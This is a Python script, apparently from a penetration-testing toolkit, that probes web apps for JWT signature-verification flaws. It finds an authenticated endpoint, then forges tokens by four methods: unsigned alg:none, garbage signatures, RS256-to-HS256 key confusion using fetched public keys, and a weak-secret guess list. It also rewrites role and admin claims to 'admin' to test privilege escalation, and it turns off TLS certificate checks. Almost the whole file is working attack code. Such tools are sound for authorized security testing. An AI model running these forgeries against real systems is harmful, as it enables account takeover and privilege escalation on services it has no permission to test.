#!/usr/bin/env python3
"""Generic JWT tampering / signature-bypass probe.

Many apps authorize requests from a JSON Web Token but fail to verify its
signature properly. The universal failure modes, none target-specific:

  A. alg:none    -- the server accepts an UNSIGNED token (header alg "none").
  B. no-verify   -- the server accepts ANY signature (garbage sig still works).
  C. key-confusion (RS256->HS256) -- the server verifies RS256 with a public key;
     an attacker re-signs with HS256 using that PUBLIC key as the HMAC secret, and
     the server (treating the key as an HMAC secret) accepts the forgery.
  D. weak HMAC secret -- an HS* token signed with a guessable secret.

This probe needs ONE valid token to tamper (the engagement's auth, exactly how a
real authenticated pentest is configured -- see RULE 0 "operator engagement
config"). It is supplied generically via NANOSTRIKE_JWT, or extracted from
NANOSTRIKE_COOKIE / an Authorization value. With no token it makes NO claim.

Method (all generic, differential):
  1. Pick an ORACLE endpoint from the discovered list: one that returns an
     authenticated response WITH the token but is rejected WITHOUT it. That proves
     the endpoint actually gates on the token, so acceptance of a forged token is
     meaningful (no false positive on a public endpoint).
  2. For each forgery strategy, send the forged token to the oracle. If the server
     responds as it did to the VALID token (and not as it did to no token), the
     signature was not properly verified -> PROVEN.
  3. If a forgery is accepted, additionally flip a privilege-looking claim
     (role/admin/isAdmin/scope/...) to demonstrate identity/privilege forgery.

Non-destructive: only re-requests the oracle (a GET/whoami-style endpoint) with
forged tokens. Writes nothing.

Usage:
    jwt-tamper <seed-url> [<discovered-url> ...]
"""
import os, sys, re, json, hmac, hashlib, base64, urllib.request, urllib.parse, ssl

UA = os.environ.get("NANOSTRIKE_USER_AGENT",
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
COOKIE = os.environ.get("NANOSTRIKE_COOKIE", "")
JWT_ENV = os.environ.get("NANOSTRIKE_JWT", "")
MAX_ORACLES = int(os.environ.get("NANOSTRIKE_JWT_ORACLES", "40"))

_SSL = ssl.create_default_context()
_SSL.check_hostname = False
_SSL.verify_mode = ssl.CERT_NONE

JWT_RE = re.compile(r"\beyJ[A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*")
# Endpoint path literals in the app's own JS bundles (same generic mining the SQL
# API probe uses): SPA collection endpoints are called over XHR and never appear
# as links, so a static crawl misses them -- but they are string literals in JS.
PATH_LIT_RE = re.compile(r"[\"'`](/(?:rest|api|auth|v\d+)/[A-Za-z0-9/_-]+)[\"'`]")
# Claims whose value looks like a privilege/identity worth escalating (generic).
PRIV_KEYS = ("role", "roles", "isadmin", "admin", "is_admin", "scope", "scopes",
             "authorities", "permissions", "group", "groups", "usertype", "type",
             "privilege", "level", "isstaff", "is_staff", "superuser")
ADMIN_WORDS = ("admin", "administrator", "superuser", "root", "owner", "staff")
# Common public-key / JWKS locations (generic, not target paths).
KEY_PATHS = ("/.well-known/jwks.json", "/jwks.json", "/jwks", "/.well-known/openid-configuration",
             "/public.pem", "/public.key", "/jwt.pub", "/keys")
# Tiny generic secret list for HS* weak-secret signing.
WEAK_SECRETS = ("secret", "password", "changeme", "jwt", "jwtsecret", "key", "admin",
                "test", "123456", "qwerty", "your-256-bit-secret", "supersecret")


def b64url(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64url_dec(seg):
    seg += "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg)


def req(url, token=None, method="GET"):
    r = urllib.request.Request(url, method=method, headers={"User-Agent": UA})
    if COOKIE:
        r.add_header("Cookie", COOKIE)
    if token is not None:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=20, context=_SSL) as resp:
            return resp.status, resp.read(65536).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(65536).decode("utf-8", "replace")
        except Exception:
            return e.code, ""
    except Exception:
        return 0, ""


def fetch(url):
    return req(url)


def fetch_big(url):
    """Fetch up to 8 MiB -- JS bundles are large and the path literals we mine may
    sit well past the first 64 KiB that req() reads for ordinary API responses."""
    r = urllib.request.Request(url, headers={"User-Agent": UA})
    if COOKIE:
        r.add_header("Cookie", COOKIE)
    try:
        with urllib.request.urlopen(r, timeout=20, context=_SSL) as resp:
            return resp.read(8 * 1024 * 1024).decode("utf-8", "replace")
    except Exception:
        return ""


def find_token(seed, extra):
    """Acquire one valid token to tamper, generically."""
    if JWT_ENV:
        m = JWT_RE.search(JWT_ENV)
        return m.group(0) if m else JWT_ENV.strip()
    for src in (COOKIE, os.environ.get("NANOSTRIKE_AUTHORIZATION", "")):
        if src:
            m = JWT_RE.search(src)
            if m:
                return m.group(0)
    # Last resort: a JWT echoed in the root page or a discovered response.
    base = "{0.scheme}://{0.netloc}".format(urllib.parse.urlparse(seed))
    _, root = fetch(base + "/")
    m = JWT_RE.search(root)
    if m:
        return m.group(0)
    return None


def mine_js_paths(seed, extra):
    """Mine the app's own JS bundles for /rest|/api|... endpoint path literals.
    Returns absolute URLs (origin + path) to add to the oracle candidate pool."""
    base = "{0.scheme}://{0.netloc}".format(urllib.parse.urlparse(seed))
    root = fetch_big(base + "/")
    js_urls = [urllib.parse.urljoin(base + "/", s)
               for s in re.findall(r'<script[^>]+src="([^"]+)"', root, re.I)]
    js_urls += [u for u in extra if re.search(r"\.(m?js)(\?|$)", u, re.I)]
    js_urls = list(dict.fromkeys(js_urls))[:10]
    paths = set()
    for u in js_urls:
        body = fetch_big(u)
        for m in PATH_LIT_RE.findall(body or ""):
            paths.add(m)
    return [base + p for p in sorted(paths)]


def split_jwt(tok):
    parts = tok.split(".")
    if len(parts) < 2:
        return None
    try:
        header = json.loads(b64url_dec(parts[0]))
        payload = json.loads(b64url_dec(parts[1]))
    except Exception:
        return None
    sig = parts[2] if len(parts) > 2 else ""
    return header, payload, sig


def encode_unsigned(header, payload, sig=""):
    return "%s.%s.%s" % (b64url(json.dumps(header, separators=(",", ":"))),
                         b64url(json.dumps(payload, separators=(",", ":"))), sig)


def encode_hs256(header, payload, secret_bytes):
    h = dict(header); h["alg"] = "HS256"
    signing = ("%s.%s" % (b64url(json.dumps(h, separators=(",", ":"))),
                          b64url(json.dumps(payload, separators=(",", ":"))))).encode()
    sig = b64url(hmac.new(secret_bytes, signing, hashlib.sha256).digest())
    return signing.decode() + "." + sig


def escalate(payload):
    """Return a copy of payload with any privilege claim pushed to 'admin'.
    Recurses into nested dicts (e.g. {"data": {"role": "customer"}})."""
    changed = [False]

    def walk(obj):
        if isinstance(obj, dict):
            out = {}
            for k, v in obj.items():
                if k.lower() in PRIV_KEYS:
                    if isinstance(v, bool):
                        out[k] = True; changed[0] = True
                    elif isinstance(v, str):
                        out[k] = "admin"; changed[0] = True
                    elif isinstance(v, list):
                        out[k] = list(v) + ["admin"]; changed[0] = True
                    else:
                        out[k] = v
                else:
                    out[k] = walk(v)
            return out
        if isinstance(obj, list):
            return [walk(x) for x in obj]
        return obj

    return walk(payload), changed[0]


def id_values(payload):
    """Pull id-looking values out of the token's own claims (generic): integers,
    numeric strings, and UUIDs, from the top level and one nesting down. Used to
    build 'fetch my own object' oracle candidates (append my id to a collection)."""
    vals = []
    uuid_re = re.compile(r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$", re.I)

    def take(v):
        if isinstance(v, bool):
            return
        if isinstance(v, int):
            vals.append(str(v))
        elif isinstance(v, str) and (v.isdigit() or uuid_re.match(v)):
            vals.append(v)

    def walk(obj, depth):
        if isinstance(obj, dict):
            for k, v in obj.items():
                take(v)
                if depth < 2 and isinstance(v, (dict, list)):
                    walk(v, depth + 1)
        elif isinstance(obj, list):
            for v in obj:
                take(v)
    walk(payload, 0)
    # De-dupe, keep order, cap.
    return list(dict.fromkeys(vals))[:6]


def pick_oracle(valid_tok, extra, payload):
    """An endpoint that is authenticated WITH the token and rejected WITHOUT it."""
    cands = []
    pref = re.compile(r"(whoami|/me\b|/me/|profile|account|current|session|user)", re.I)
    seen = set()
    paths_only = []
    for u in extra:
        if not re.match(r"^https?://", u):
            continue
        pu = urllib.parse.urlparse(u)
        if pu.path in seen:
            continue
        seen.add(pu.path)
        cands.append(u)
        paths_only.append((pu.scheme + "://" + pu.netloc, pu.path))
    # Generic expansion: append the token's own id values to each discovered
    # collection path (one that does not already end in an id segment). This
    # surfaces 'GET /collection/{my-id}' gated endpoints a link crawler never
    # emits. Target-agnostic -- ids come from the token, paths from discovery.
    ids = id_values(payload)
    tail_id = re.compile(r"/([0-9]+|[0-9a-f-]{8,})/?$", re.I)
    for origin, path in paths_only:
        if tail_id.search(path):
            continue
        base_path = path.rstrip("/")
        for idv in ids:
            u2 = origin + base_path + "/" + idv
            if urllib.parse.urlparse(u2).path not in seen:
                seen.add(urllib.parse.urlparse(u2).path)
                cands.append(u2)
    # Prefer identity-looking endpoints, then the rest; cap work.
    cands.sort(key=lambda u: 0 if pref.search(u) else 1)
    for u in cands[:MAX_ORACLES]:
        sv, bv = req(u, token=valid_tok)
        if sv not in (200, 201):
            continue
        sn, bn = req(u, token=None)
        # Gated: valid token authorized, no token rejected (and bodies differ).
        if sn in (401, 403) or (sn != sv) or (bn != bv and sn >= 400):
            return u, (sv, bv), (sn, bn)
    return None, None, None


def accepted(status, text, valid_resp, noauth_resp):
    """Is a forged token treated like the VALID token (not like no token)?"""
    sv = valid_resp[0]
    sn = noauth_resp[0]
    if status != sv:
        return False
    if sv == sn:          # oracle not actually gated -> cannot conclude
        return False
    return True


def main():
    if len(sys.argv) < 2:
        print("usage: jwt-tamper <seed-url> [<url> ...]", file=sys.stderr)
        return 2
    seed = sys.argv[1]
    if not re.match(r"^https?://", seed):
        seed = "http://" + seed
    extra = sys.argv[2:]
    base = "{0.scheme}://{0.netloc}".format(urllib.parse.urlparse(seed))

    tok = find_token(seed, extra)
    if not tok:
        print("[jwt-tamper] no token available to tamper "
              "(supply NANOSTRIKE_JWT or NANOSTRIKE_COOKIE) — no claim made", file=sys.stderr)
        return 0
    parsed = split_jwt(tok)
    if not parsed:
        print("[jwt-tamper] supplied credential is not a decodable JWT — no claim", file=sys.stderr)
        return 0
    header, payload, _sig = parsed
    alg = str(header.get("alg", "")).lower()
    print("[jwt-tamper] token alg=%s ; claims=%s" % (alg, ",".join(payload.keys())), file=sys.stderr)

    # Self-sufficient discovery: add JS-mined collection endpoints to the crawl.
    mined = mine_js_paths(seed, extra)
    if mined:
        print("[jwt-tamper] JS-mined %d endpoint path(s) for oracle candidates"
              % len(mined), file=sys.stderr)
    oracle, vresp, nresp = pick_oracle(tok, extra + mined, payload)
    if not oracle:
        print("[jwt-tamper] no gated oracle endpoint found among %d discovered "
              "(need one that is authorized with the token and rejected without) "
              "— no claim" % len(extra), file=sys.stderr)
        return 0
    print("[jwt-tamper] oracle=%s (valid->%s, no-token->%s)"
          % (urllib.parse.urlparse(oracle).path, vresp[0], nresp[0]), file=sys.stderr)

    esc_payload, did_esc = escalate(payload)
    proven = []

    def try_token(label, forged, note):
        st, tx = req(oracle, token=forged)
        if accepted(st, tx, vresp, nresp):
            # Stronger: does an escalated-claim forgery also get accepted?
            esc_ok = ""
            if did_esc:
                fe = forged_escalated.get(label)
                if fe:
                    es, _ = req(oracle, token=fe)
                    if accepted(es, _, vresp, nresp):
                        esc_ok = " + privilege-escalated claim accepted"
            print("[PROVEN] JWT %s: forged token accepted on %s (valid->%s, no-token->%s, "
                  "forged->%s)%s | %s"
                  % (label, urllib.parse.urlparse(oracle).path, vresp[0], nresp[0], st, esc_ok, note))
            proven.append(label)
            return True
        return False

    # Pre-build escalated variants per strategy for the stronger proof.
    forged_escalated = {}

    # A. alg:none (several casings), unsigned.
    for none_alg in ("none", "None", "NONE", "nOnE"):
        h = dict(header); h["alg"] = none_alg
        forged_escalated["alg:none"] = encode_unsigned(h, esc_payload) if did_esc else None
        if try_token("alg:none", encode_unsigned(h, payload), "unsigned token accepted"):
            break

    # B. no signature verification (keep alg, replace sig with garbage).
    if "no-verify" not in proven:
        garbage = encode_unsigned(header, payload, "ZZZZinvalidsignatureZZZZ")
        forged_escalated["no-verify"] = encode_unsigned(header, esc_payload, "ZZZZinvalidsignatureZZZZ") if did_esc else None
        try_token("no-verify", garbage, "any/garbage signature accepted")

    # C. RS256->HS256 key confusion using a fetched public key as the HMAC secret.
    if alg.startswith("rs") or alg.startswith("es") or alg.startswith("ps"):
        keys = []
        for kp in KEY_PATHS:
            s, body = fetch(base + kp)
            if s == 200 and body:
                # Collect PEM blocks and raw JWKS 'n'/'x5c' material as secret bytes.
                for pem in re.findall(r"-----BEGIN [A-Z ]+-----.*?-----END [A-Z ]+-----", body, re.S):
                    keys.append(pem.encode())
                keys.append(body.encode())  # whole doc, verbatim (some impls use it raw)
        for i, kb in enumerate(dict.fromkeys(keys)):
            fe = encode_hs256(header, esc_payload, kb) if did_esc else None
            forged_escalated["key-confusion(RS->HS)"] = fe
            if try_token("key-confusion(RS->HS)", encode_hs256(header, payload, kb),
                         "RS256 public key accepted as HMAC secret"):
                break

    # D. weak HMAC secret (only when the token itself is HS*).
    if alg.startswith("hs"):
        for sec in WEAK_SECRETS:
            fe = encode_hs256(header, esc_payload, sec.encode()) if did_esc else None
            forged_escalated["weak-secret"] = fe
            if try_token("weak-secret", encode_hs256(header, payload, sec.encode()),
                         "HMAC secret %r guessed" % sec):
                break

    print("[jwt-tamper] %d JWT signature-bypass(es) proven" % len(proven), file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
